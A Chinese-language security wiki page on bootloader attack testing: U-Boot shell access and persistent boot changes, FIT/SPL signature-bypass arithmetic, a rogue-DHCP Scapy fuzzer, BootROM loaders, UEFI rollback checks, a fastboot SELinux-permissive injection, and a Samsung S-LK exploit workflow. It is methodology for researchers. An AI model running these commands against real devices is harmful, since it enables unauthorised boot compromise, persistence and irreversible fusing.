# <span class="translation-source-anchor" id="bootloader-testing"></span>引导加载程序测试

{{#include ../../banners/hacktricks-training.md}}

以下步骤适用于修改设备启动配置，以及测试 U-Boot 和 UEFI 类加载程序等引导加载程序。重点是获取早期代码执行权限、评估签名和回滚保护，并利用恢复或网络启动路径。

相关：通过修补 bl2_ext 绕过 MediaTek 安全启动：

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>U-Boot 快速入手与环境变量利用

1. 进入解释器 Shell
   - 启动期间，在 `bootcmd` 执行前按下已知的中断键（通常是任意键、0、空格，或特定于开发板的“魔术”按键组合），即可进入 U-Boot 提示符。<sup>[[1]](#references)</sup>

2. 检查启动状态和变量
   - 实用命令：
     - `printenv`（转储环境变量）
     - `bdinfo`（开发板信息、内存地址）
     - `help bootm; help booti; help bootz`（支持的内核启动方式）
     - `help ext4load; help fatload; help tftpboot`（可用的加载程序）

3. 修改启动参数以获取 root Shell
   - 追加 `init=/bin/sh`，使内核进入 Shell，而不是正常启动 init：
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. 从你的 TFTP 服务器进行网络启动
   - 配置网络并从局域网获取内核/FIT 镜像：
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. 通过环境变量持久化更改
   - 如果环境变量存储未设为写保护，你可以持久化控制权：
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - 检查 `bootcount`、`bootlimit`、`altbootcmd`、`boot_targets` 等会影响回退路径的变量。配置不当的值可能让你反复中断启动并进入 Shell。

6. 检查调试/不安全功能
   - 检查以下内容：`bootdelay` > 0、`autoboot` 已禁用、不受限制的 `usb start; fatload usb 0:1 ...`、通过串口执行 `loady`/`loads` 的能力、从不可信介质执行 `env import`，以及未经签名检查便加载的内核/ramdisk。

7. U-Boot 镜像/验证测试
   - 如果平台声称使用 FIT 镜像实现安全/验证启动，请分别尝试未签名和遭篡改的镜像：
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - 缺少 `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE`，或采用旧式 `verify=n` 行为，通常会导致任意有效载荷都能启动。
   - 不要止步于简单的允许/拒绝结果：近期 FIT 研究表明，验证路径本身可能成为预认证攻击面。对外部存储的 FIT 数据（`data-offset`、`data-position`、`data-size`）、签名配置选择、`loadables` 以及 overlay / `extra-conf` 处理进行负向测试。
   - 如果你有匹配的源代码树，`test/vboot/vboot_test.sh` 可以快速复现 U-Boot sandbox 中的 FIT 验证行为，再动手测试真实硬件。<sup>[[10]](#references)</sup>

8. 标准启动（`bootstd`）、`extlinux` 和脚本启动流程
   - 在现代 U-Boot 构建中，`bootcmd` 往往只是标准启动的封装。这意味着，即使可见的环境看起来无害，可写介质、PXE 或 SPI 闪存也可能成为真正的信任边界。
   - `extlinux` bootmeth 会在 `/` 和 `/boot` 下搜索 `extlinux/extlinux.conf`；脚本 bootmeth 则先搜索 `boot.scr.uimg`，再搜索 `boot.scr`。网络启动时，脚本文件名可能来自 `boot_script_dhcp`。
   - 实用的初步排查命令：
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - 可测试的滥用场景：在 `boot_targets` 中优先级更高、由攻击者控制的 USB/SD 介质；可写的 `/boot/extlinux/extlinux.conf`；提供 `boot.scr` 的恶意 TFTP 服务器；或通过 `script_offset_f` 执行 SPI 闪存中的脚本。
   - 如果平台依赖 FIT 验证，请确保配置在配置级别签名，而不仅仅是对每个映像分别签名；`required-mode=all` 比接受任意一个必需密钥更严格。

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>SPL 在验证前复制外部 FIT 数据

对于 SPL FIT 加载，即使配置签名完好，也不能保证外部载荷元数据安全。U-Boot 不会将 `data-position`、`data-offset` 和 `data-size` 纳入签名配置属性。在受影响的 `load_simple_fit()` 路径中，SPL 会根据这些字段计算源偏移量和复制长度，然后调用 `info->read()` **再**检查映像哈希。因此，攻击者可以利用经过精心构造的 FIT，在不伪造签名的情况下覆盖可写启动介质中的 RAM。带签名的 `load` 属性通常会固定目标地址，因此首先要确定，过长的复制是否能从该地址覆盖到栈或其他控制数据。<sup>[[15]](#references)[[16]](#references)</sup>

应追踪板卡实际使用的加载器和内存映射，而不要想当然地认为它会读取闪存：已演示的 RAM 加载器实际调用了 `spl_ram_load_read()` 和 `memcpy()`。在调用点记录 `fit_offset` 以及读取器添加的任何 FIT 基址、加载器的块长度（`spl_get_bl_len(info)`）、任何特定于分支的对齐方式、最终的 `read_offset` 和传输 `size`、目标地址 `src_ptr`，以及保存的返回地址位置。检查一个连续的映射源区域是否覆盖所需的复制距离、是否与目标地址重叠，以及源位置上的字节能否提供一个指向攻击者控制的 FIT 数据的指针。如果完整指针无法满足加载器的对齐约束，则可使用通用的[部分覆盖返回地址技术](../../binary-exploitation/stack-overflow/ret2win/)。<sup>[[16]](#references)</sup>

在研究人员的 32 位 AST2600 测试构建中，`src_ptr` 为 `0x80001000`，而 `memcpy` 保存的返回地址位于 `0x902ffe24`。他们使用了一个经过修改的上游构建，采用 OpenBMC 的栈放置和对齐辅助函数：RAM 读取器添加了 `0x10000` 的 FIT 基址，而这些辅助函数会将源偏移量向下取整到 `ARCH_DMA_MINALIGN`（64 字节）的边界。在 `0x902fffe4` 处的一个合适的小端指针，加上恰好少复制一个字节的长度，只修改了保存的返回地址的低三字节，同时保留了已知为零的高字节。而上游 RAM 加载器使用的块长度为一个字节，因此这种 64 字节对齐和部分覆盖变通方法并非 SPL 的通用要求。对于每种构建，都要重新推导地址、加载器块长度和复制范围。在下面的原始计算中，`fit_offset` 表示 RAM 读取器实际添加的 FIT 基址，而不一定是传给 `load_simple_fit()` 的参数。<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

上游修复会在 `info->read()` 之前，对原始 `data-size` 和 **按块对齐的**传输大小都进行限制。其 overlay 路径会传入缓冲区的实际容量，而其他调用方使用 `CONFIG_SYS_BOOTM_LEN`；这只是一个宽松的上限，并不能证明目标区域有这么多可用内存。评估厂商分支时，请确认这些检查确实存在，并将允许的复制范围与开发板实际的 SPL 堆栈及保留区域进行比较。<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>网络启动攻击面（DHCP/PXE）与恶意服务器

9. PXE/DHCP 参数模糊测试
   - U-Boot 的传统 BOOTP/DHCP 处理曾存在内存安全问题。例如，CVE‑2024‑42040 描述了通过精心构造的 DHCP 响应泄露内存的情况，可将 U-Boot 内存中的字节泄露到网络上。<sup>[[4]](#references)</sup>使用过长或边界情况的值（选项 67 bootfile-name、厂商选项、file/servername 字段）测试 DHCP/PXE 代码路径，并观察是否出现挂起或信息泄露。
   - 用于在网络启动期间测试启动参数的最简 Scapy 代码片段：
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - 还要验证 PXE 文件名字段在传递给后续阶段的操作系统侧配置脚本时，是否未经清理就传入 shell/加载器逻辑。

10. 恶意 DHCP 服务器命令注入测试
   - 搭建恶意 DHCP/PXE 服务，并尝试在文件名或选项字段中注入字符，以触达启动链后续阶段的命令解释器。Metasploit 的 DHCP 辅助模块、`dnsmasq` 或自定义 Scapy 脚本都很适用。请先隔离实验网络。

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>会覆盖正常启动流程的 SoC ROM 恢复模式

许多 SoC 都提供 BootROM“加载器”模式，即使闪存映像无效，也会通过 USB/UART 接收代码。如果安全启动熔丝未熔断，这可能让攻击者在启动链极早期就获得任意代码执行能力。

- NXP i.MX（串行下载模式）
  - 工具：`uuu`（mfgtools3）或 `imx-usb-loader`。
  - 示例：`imx-usb-loader u-boot.imx`，将自定义 U-Boot 推送并从 RAM 运行。
- Allwinner（FEL）
  - 工具：`sunxi-fel`。
  - 示例：`sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` 或 `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`。
- Rockchip（MaskROM）
  - 工具：`rkdeveloptool`。
  - 示例：`rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin`，用于暂存加载器并上传自定义 U-Boot。

评估设备是否已烧录安全启动 eFuse/OTP。若没有，BootROM 下载模式通常可通过直接从 SRAM/DRAM 执行你的第一阶段载荷，绕过任何更高层的验证（U-Boot、内核、根文件系统）。

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI/PC 类引导加载程序：快速检查

11. ESP 篡改、回滚和密钥注册测试
   - 挂载 EFI 系统分区（ESP），并检查引导加载程序组件：`EFI/Microsoft/Boot/bootmgfw.efi`、`EFI/BOOT/BOOTX64.efi`、`EFI/ubuntu/shimx64.efi`、`grubx64.efi`、厂商徽标路径。
   - 在可能的情况下，从操作系统导出安全启动状态和密钥数据库：
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - 如果平台处于设置模式、接受未经身份验证的密钥注册，或出厂时使用测试/默认平台密钥（PKfail 类），本地管理员或拥有物理访问权限的攻击者便可注册自己的 KEK/db，同时让安全启动看起来仍处于“启用”状态，却启动任意 EFI 二进制文件。<sup>[[3]](#references)</sup>
   - 如果安全启动撤销列表（dbx）不是最新的，可尝试使用降级版本或已知存在漏洞的签名引导组件启动。如果平台仍信任旧版 shim/引导管理器，通常就能从 ESP 加载自己的内核或 `grub.cfg`，以获得持久化能力。
   - 在 Windows 上，即使主机已安装补丁，如果固件 `dbx` 中仍未包含 `Microsoft Windows Production PCA 2011` 签署者，仍可能接受存在漏洞的签名引导管理器， 正如 BlackX 案例中所见。<sup>[[13]](#references)[[14]](#references)</sup>类似 Baton Drop 的绕过手法可注册攻击者的 MOK；随后，合法的 shim 可在之后的启动过程中加载由该密钥签名的 EFI 负载。<sup>[[12]](#references)[[13]](#references)</sup>之后撤销旧版 Windows 签署者并不会移除已注册的 MOK， 因此，只要该 shim 仍受信任，基于 shim 的路径就可能持续存在。<sup>[[12]](#references)</sup>
   - 在授权的 UEFI 设备上测试此回滚路径之前，请检查**固件实际生效的撤销状态**，而不仅仅是 Windows 更新历史记录。<sup>[[13]](#references)[[14]](#references)</sup>Microsoft 提供了以下只读的提升权限 PowerShell 命令，用于检查 `dbx` 中的 2011 签署者：<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` 只能作为线索：请在可恢复的实验环境中确认具体的签名引导组件及其他撤销项。<sup>[[12]](#references)[[14]](#references)</sup>待处理的注册表更新或过期的签名证书，并不等同于已完成的 `dbx` 撤销。<sup>[[13]](#references)[[14]](#references)</sup>

12. 过期 shim / SBAT / dbx 撤销测试
   - 如果撤销列表已过期，旧版微软签名 shim 和厂商分支仍可能成为类似 BYOVD 的引导工具包攻击途径。在隔离的实验环境中，将历史上存在漏洞的 shim 放到 ESP 上，并尝试链式加载自己的 `grubx64.efi` 或内核。<sup>[[11]](#references)</sup>
   - 快速排查：
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - 如果 shim 尽管已列入撤销列表仍能运行，说明固件/操作系统的 `dbx` 更新已过期，或者信任一个从未继承上游 SBAT 防护的分支加载程序。

13. 引导徽标解析漏洞（LogoFAIL 类）
   - 多个 OEM/IBV 固件的 DXE 存在处理引导徽标时的图像解析漏洞。如果攻击者能将特制图像放入 ESP 上的厂商专用路径（例如 `\EFI\<vendor>\logo\*.bmp`）并重启，即使已启用安全启动，也可能在引导早期执行代码。测试平台是否接受用户提供的徽标，以及操作系统是否可写入这些路径。<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Android/Qualcomm ABL + GBL（Android 16）信任缺口

对于使用 Qualcomm ABL 加载 **通用引导加载程序库（GBL）** 的 Android 16 设备，请确认 ABL 是否会对其从 `efisp` 分区加载的 UEFI 应用进行**身份验证**。如果 ABL 只检查 UEFI 应用是否**存在**而不验证签名，那么对 `efisp` 的写入原语就会在启动时造成**操作系统启动前的未签名代码执行**。<sup>[[6]](#references)[[7]](#references)</sup>

实用检查与滥用途径：

- **efisp 写入原语**：你需要一种方法，将自定义 UEFI 应用写入 `efisp`（root/特权服务、OEM 应用漏洞、恢复/fastboot 路径）。没有这一点，就无法直接触达 GBL 加载缺口。<sup>[[6]](#references)</sup>
- **fastboot OEM 参数注入**（ABL 漏洞）：某些版本会接受 `fastboot oem set-gpu-preemption` 中的额外令牌，并将它们附加到内核命令行。可利用这一点强制启用宽松 SELinux，从而写入受保护的分区：
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  如果设备已打补丁，该命令应拒绝额外参数。<sup>[[5]](#references)[[6]](#references)</sup>
- **通过持久标志解锁引导加载程序**：引导阶段载荷可以翻转持久解锁标志（例如 `is_unlocked=1`、`is_unlocked_critical=1`），绕过 OEM 服务器/审批门槛，模拟 `fastboot oem unlock`。这会在下一次重启后造成持久的状态变更。<sup>[[6]](#references)</sup>

防御/排查说明：

- 确认 ABL 是否会对来自 `efisp` 的 GBL/UEFI 载荷执行签名验证。如果没有，应将 `efisp` 视为高风险持久化攻击面。
- 确认 ABL fastboot OEM 处理程序是否已打补丁，以**验证参数数量**并拒绝额外令牌。<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>三星 S-LK 压缩下载回调覆盖与 KEY2 熔丝配置

S-LK PoC 为 Exynos `s5e8825` 和 `s5e9925` 实现了这条本地 USB 路径；仅凭型号名称不足以确定兼容性。<sup>[[17]](#references)</sup>它通过 Odin 下载协议暂存加载器， 推进压缩下载输出，直到 USB 响应回调可被触达，并将该回调替换为指向暂存代码的指针。<sup>[[19]](#references)</sup>其解析器会根据提供的 LK 镜像推导回调、缓冲区布局、块 I/O 例程和可执行映射，并拒绝意外布局，但无法确认设备运行的就是同一镜像。<sup>[[18]](#references)</sup>与未熔丝配置的 BootROM 下载路径不同， 这种方法首先在正在运行的引导加载程序中取得代码执行权，然后改变其信任状态。<sup>[[19]](#references)[[21]](#references)</sup>

使用匹配的原厂引导加载程序归档和设备 PIT，并提供 `sign_bl.py` 所需的签名材料。<sup>[[20]](#references)</sup>签名工具会在写入 重新签名的输出文件前，检查 BL/PIT 产品标识和分区大小。<sup>[[20]](#references)</sup>使用签名工作流前，先用 Cargo 构建仓库中的 Rust Android 重签名工具。<sup>[[17]](#references)</sup>构建脚本会调用偏移解析器，并为其加载器打包引导加载程序和 PIT；不要重复使用其他构建版本的偏移或捆绑包。<sup>[[22]](#references)</sup>通过 libusb 访问处于 Odin 模式的手机后，文档所述工作流如下：<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

加载器会验证捆绑包和 PIT 映射，调用 OTP 服务写入并激活 Secure Boot KEY2， 随后通过 LK 块 I/O 例程刷写引导加载程序镜像和 PIT，并进行回读哈希校验。<sup>[[21]](#references)</sup> **熔丝操作先于刷写**：之后若刷写出错，信任状态可能已经改变，但匹配的镜像集却未能完整写入。<sup>[[21]](#references)</sup>应将此视为对可恢复性敏感的引导链操作， 而不是适用于其他三星平台的通用解锁方法。<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>硬件注意事项

在早期启动阶段操作 SPI/NAND 闪存时（例如通过接地引脚绕过读取）务必谨慎，并始终查阅闪存数据手册。短接时机不当可能损坏设备或编程器。

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>说明及其他提示

- 尝试使用 `env export -t ${loadaddr}` 和 `env import -t ${loadaddr}` 在 RAM 与存储设备之间移动环境变量数据块；某些平台允许未经身份验证便从可移动介质导入环境变量。
- 对于通过 `extlinux.conf` 启动的 Linux 系统，如果未启用签名检查，通常只需修改启动分区上的 `APPEND` 行（注入 `init=/bin/sh` 或 `rd.break`）即可。
- 如果目标设备使用双槽位 / A/B 更新，请查看[固件分析概述](README.md)中有关防回滚和槽位不同步的技术，以免遗漏引导加载程序之外仅与更新程序相关的信任漏洞。
- 如果用户空间提供了`fw_printenv/fw_setenv`，请确认`/etc/fw_env.config`与实际的环境变量存储区相符。偏移量配置错误会导致读写错误的 MTD 区域。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [固件安全测试方法](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [发现 LogoFAIL：系统启动期间图像解析的危险](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail：不受信任的平台密钥削弱了 UEFI 生态系统中的安全启动](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [CVE-2024-42040 详情](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [抢先一步：利用两个未经净化的字符串解锁小米设备](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Qualcomm Snapdragon 8 Elite GBL 漏洞利用可让攻击者解锁引导加载程序](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [通用引导加载程序（GBL）架构](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg：修复将不受信任的输入传播到内核命令行的问题](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg：为 set-hw-fence-value 命令添加检查](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [无法启动：破坏 U-Boot 的 FIT 签名验证](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [漏洞说明 VU#616257——由 Microsoft 签名的 UEFI shim 引导加载程序易受安全启动绕过攻击](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus UEFI 引导套件：神话已获证实](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX：类似 BlackLotus 的 UEFI 引导套件](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [如何管理 Windows 启动管理器撤销项以应对安全启动变更](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot 补丁：读取外部数据前限制其大小](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [隐藏的 beneFIT：绕过 U-Boot SPL 中的签名验证](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546：S-LK 加载未签名代码](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [S-LK 平台偏移解析器](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odin 加载器和熔丝驱动程序](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LK 引导加载程序和 PIT 签名工作流程](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK 加载器有效载荷](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [S-LK 加载器构建脚本](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
